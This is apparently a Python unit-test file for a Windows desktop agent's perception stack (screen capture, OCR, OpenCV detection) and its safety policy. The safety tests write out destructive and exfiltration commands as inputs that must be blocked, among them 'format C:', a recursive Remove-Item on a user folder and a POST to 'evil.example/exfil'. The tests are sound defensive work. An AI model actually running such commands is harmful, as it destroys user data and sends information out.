"""Unit & real Windows integration tests for Stage 1 perception, async frame buffer, OCR, CV, and safety."""
from __future__ import annotations

import sys
import tempfile
import time
import unittest
import uuid
from pathlib import Path

import cv2
import numpy as np
from PIL import Image, ImageDraw, ImageFont

ROOT = Path(__file__).resolve().parents[1]
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))

from eval_pc_v2.fixtures import VisualCanvasApp
from fastly_agent.perception import (
    AsyncFrameBuffer,
    BitBltBackend,
    DxgiDuplicationBackend,
    PrintWindowBackend,
    WinRtOcrEngine,
    analyze_frame_cv,
    detect_motion_and_changes,
    ensure_per_monitor_dpi_v2,
    get_monitors,
    get_virtual_screen_rect,
)
from fastly_agent.safety import AuthorizedSessionPolicy, redact_sensitive_text


class TestPerceptionAndSafety(unittest.TestCase):
    def test_dpi_and_monitors_and_virtual_rect(self) -> None:
        ensure_per_monitor_dpi_v2()
        l, t, r, b = get_virtual_screen_rect()
        self.assertGreater(r - l, 100)
        self.assertGreater(b - t, 100)
        mons = get_monitors()
        self.assertGreaterEqual(len(mons), 1)
        self.assertGreater(mons[0]["dpi"], 0)

    def test_capture_backends_and_bounded_buffer_staleness(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            sid = f"CAP-{uuid.uuid4().hex[:4].upper()}"
            with VisualCanvasApp(Path(td), sid, mode="static", seed=12, target_color="green", target_shape="circle") as app:
                time.sleep(0.25)
                pw = PrintWindowBackend().capture(app.hwnd)
                self.assertIsNotNone(pw)
                assert pw is not None
                self.assertGreater(pw.width, 100)
                self.assertGreater(float(pw.pixels_bgr.std()), 5.0)

                bb = BitBltBackend().capture(app.hwnd)
                self.assertIsNotNone(bb)
                assert bb is not None
                self.assertGreater(bb.width, 100)

                dx = DxgiDuplicationBackend()
                self.assertTrue(dx.dxgi_available or bool(dx.dxgi_init_error))

                with AsyncFrameBuffer(app.hwnd, backend="print_window", target_fps=25.0, max_frames=6) as buf:
                    time.sleep(0.45)
                    m = buf.metrics()
                    self.assertGreater(m["frames_captured"], 3)
                    self.assertLessEqual(len(buf.get_recent_frames(10)), 6)
                    frame, stale, reason = buf.get_fresh_frame(max_age_ms=500.0)
                    self.assertIsNotNone(frame)
                    self.assertFalse(stale, reason)
                time.sleep(0.15)
                _f, stale2, reason2 = buf.get_fresh_frame(max_age_ms=50.0)
                self.assertTrue(stale2)
                self.assertIn("stale", reason2)

    def test_opencv_shape_color_and_motion_detection(self) -> None:
        f1 = np.full((300, 400, 3), 240, dtype=np.uint8)
        cv2.circle(f1, (100, 150), 32, (230, 110, 20), -1)  # blue circle
        cv2.rectangle(f1, (260, 100), (330, 170), (50, 190, 50), -1)  # green rect
        obs = analyze_frame_cv(f1, origin_rect=(10, 20, 410, 320))
        self.assertTrue(obs["ok"])
        colors = {(o["color"], o["shape"]) for o in obs["objects"]}
        self.assertIn(("blue", "circle"), colors)
        self.assertIn(("green", "rect"), colors)

        f2 = np.full((300, 400, 3), 240, dtype=np.uint8)
        cv2.circle(f2, (116, 150), 32, (230, 110, 20), -1)
        cv2.rectangle(f2, (260, 100), (330, 170), (50, 190, 50), -1)
        mot = detect_motion_and_changes(f1, f2, dt_s=0.2, origin_rect=(0, 0, 400, 300), lead_s=0.1)
        self.assertTrue(mot["ok"])
        self.assertIsNotNone(mot["motion"])
        self.assertGreater(mot["motion"]["vx_px_s"], 50.0)

    def test_winrt_ocr_english_and_russian(self) -> None:
        img = Image.new("RGB", (480, 140), (255, 255, 255))
        d = ImageDraw.Draw(img)
        try:
            font = ImageFont.truetype("C:/Windows/Fonts/arial.ttf", 36)
        except Exception:
            font = ImageFont.load_default()
        d.text((20, 20), "FASTLY READY 2026", fill=(0, 0, 0), font=font)
        d.text((20, 75), "ПРИВЕТ МИР ТЕСТ", fill=(0, 0, 0), font=font)
        bgr = cv2.cvtColor(np.array(img), cv2.COLOR_RGB2BGR)
        ocr = WinRtOcrEngine()
        try:
            en = ocr.recognize_bgr(bgr, lang="en-US")
            ru = ocr.recognize_bgr(bgr, lang="ru")
            self.assertTrue(en["ok"], en)
            self.assertIn("FASTLY", en["text"].upper())
            self.assertTrue(ru["ok"], ru)
            self.assertIn("ПРИВЕТ", ru["text"].upper())
        finally:
            ocr.close()

    def test_safety_policy_and_redaction(self) -> None:
        pol = AuthorizedSessionPolicy(
            capture_authorized=True,
            input_authorized=True,
            allowed_window_patterns=("PCV2-OK",),
            strict_window_scope=True,
        )
        ok, _ = pol.check_window_allowed("FastlyDesk [PCV2-OK]", for_input=True)
        self.assertTrue(ok)
        ok_uac, msg_uac = pol.check_window_allowed("User Account Control [PCV2-OK]", for_input=True)
        self.assertFalse(ok_uac)
        self.assertIn("UAC", msg_uac)
        ok_other, _ = pol.check_window_allowed("Telegram Desktop", for_input=True)
        self.assertFalse(ok_other)
        ok_del, _ = pol.check_command_allowed("Remove-Item -Recurse -Force C:\\Users\\test")
        self.assertFalse(ok_del)
        ok_local, _ = pol.check_command_allowed("Invoke-WebRequest -Method POST http://127.0.0.1:8080/api")
        self.assertTrue(ok_local)
        ok_ext, _ = pol.check_command_allowed("Invoke-WebRequest -Method POST https://evil.example/exfil")
        self.assertFalse(ok_ext)

        pol.trigger_stop("unit_test")
        ok_stop, _ = pol.check_window_allowed("FastlyDesk [PCV2-OK]", for_input=True)
        self.assertFalse(ok_stop)
        self.assertGreaterEqual(len(pol.guard_triggers), 4)

        raw = "password=SuperSecret123! key=sk-abcdefghijklmno12345"
        clean = redact_sensitive_text(raw)
        self.assertNotIn("SuperSecret123!", clean)
        self.assertNotIn("sk-abcdefghijklmno12345", clean)
        self.assertIn("[REDACTED]", clean)

    def test_desktop_policy_visual_click_and_swm_isolation(self) -> None:
        from eval_pc_v2.fixtures import SimulatedUacDialog
        from eval_pc_v2.verifier import verify_spec
        from fastly_agent.swm.skill_runtime import SkillContext
        from fastly_agent.tools.desktop import DesktopTools
        from fastly_agent.tools.files import FileTools
        from fastly_agent.tools.shell import ShellTool

        with tempfile.TemporaryDirectory() as td:
            td_p = Path(td)
            # 1. UAC dialog blocked + unauthorized window blocked + release_all_keys
            sid_uac = f"UAC-{uuid.uuid4().hex[:4].upper()}"
            with SimulatedUacDialog(td_p, sid_uac) as dlg:
                pol = AuthorizedSessionPolicy(
                    capture_authorized=True,
                    input_authorized=True,
                    allowed_window_patterns=(sid_uac,),
                    strict_window_scope=True,
                )
                dt = DesktopTools(td_p / "shots", allow_input=True, session_policy=pol)
                try:
                    res = dt.uia_action(dlg.title, "btnYes", action="invoke")
                    self.assertFalse(res["ok"])
                    self.assertTrue(res.get("guarded"))
                    self.assertFalse(dlg.flag_file.exists())
                    rel = dt.release_all_keys()
                    self.assertTrue(rel["ok"])
                finally:
                    dt.close()

            # 2. SWM SkillContext refuses disallowed tool escalation
            ctx = SkillContext(
                FileTools(td_p),
                ShellTool(td_p),
                DesktopTools(td_p / "shots", allow_input=False),
                allowed_tools=frozenset({"desktop_uia_inspect"}),
            )
            esc = ctx.shell("Write-Output ESCAPED")
            self.assertFalse(esc["ok"])
            self.assertTrue(esc.get("guarded"))

            # 3. Live visual_click hits TARGET on non-UIA VisualCanvasApp (verified independently!)
            sid_v = f"VC-{uuid.uuid4().hex[:4].upper()}"
            with VisualCanvasApp(td_p, sid_v, mode="static", seed=17, target_color="green", target_shape="circle") as vis:
                time.sleep(0.3)
                pol_v = AuthorizedSessionPolicy(
                    capture_authorized=True,
                    input_authorized=True,
                    allowed_window_patterns=(sid_v,),
                    strict_window_scope=True,
                )
                dt_v = DesktopTools(td_p / "shots", allow_input=True, session_policy=pol_v)
                try:
                    res_vc = dt_v.visual_click(vis.title, color="green", shape="circle")
                    self.assertTrue(res_vc.get("ok"), res_vc)
                    self.assertGreater(res_vc.get("frame_to_action_ms", 0.0), 0.0)
                finally:
                    dt_v.close()
                v_out = verify_spec({"kind": "visual_static", "log_path": str(vis.log_path)})
                self.assertTrue(v_out["full_pass"], v_out)

    def test_yellow_vs_orange_hsv_and_shell_bypass_guard(self) -> None:
        from fastly_agent.tools.shell import ShellTool

        # Golden yellow RGB(249, 199, 29) -> BGR(29, 199, 249) must classify as yellow, not orange.
        img = np.zeros((220, 320, 3), dtype=np.uint8)
        cv2.circle(img, (90, 120), 34, (29, 199, 249), -1)   # yellow
        cv2.circle(img, (220, 120), 34, (0, 140, 251), -1)   # orange
        obs = analyze_frame_cv(img, ignore_top_px=0)
        found = {(o["color"], o["shape"]) for o in obs["objects"]}
        self.assertIn(("yellow", "circle"), found, obs["objects"])
        self.assertIn(("orange", "circle"), found, obs["objects"])

        # format C: must be blocked unconditionally, and stripping -Force after block must stay blocked.
        self.assertIsNotNone(ShellTool.is_blocked("format C:"))
        self.assertIsNotNone(ShellTool.is_blocked("format.com D: /q"))
        pol = AuthorizedSessionPolicy(capture_authorized=True, input_authorized=True)
        ok1, _ = pol.check_command_allowed("Remove-Item keep_me.txt -Force; format C:")
        self.assertFalse(ok1)
        ok2, msg2 = pol.check_command_allowed("Remove-Item keep_me.txt")
        self.assertFalse(ok2, msg2)
        ok3, _ = pol.check_command_allowed("format C:")
        self.assertFalse(ok3)


if __name__ == "__main__":
    unittest.main()
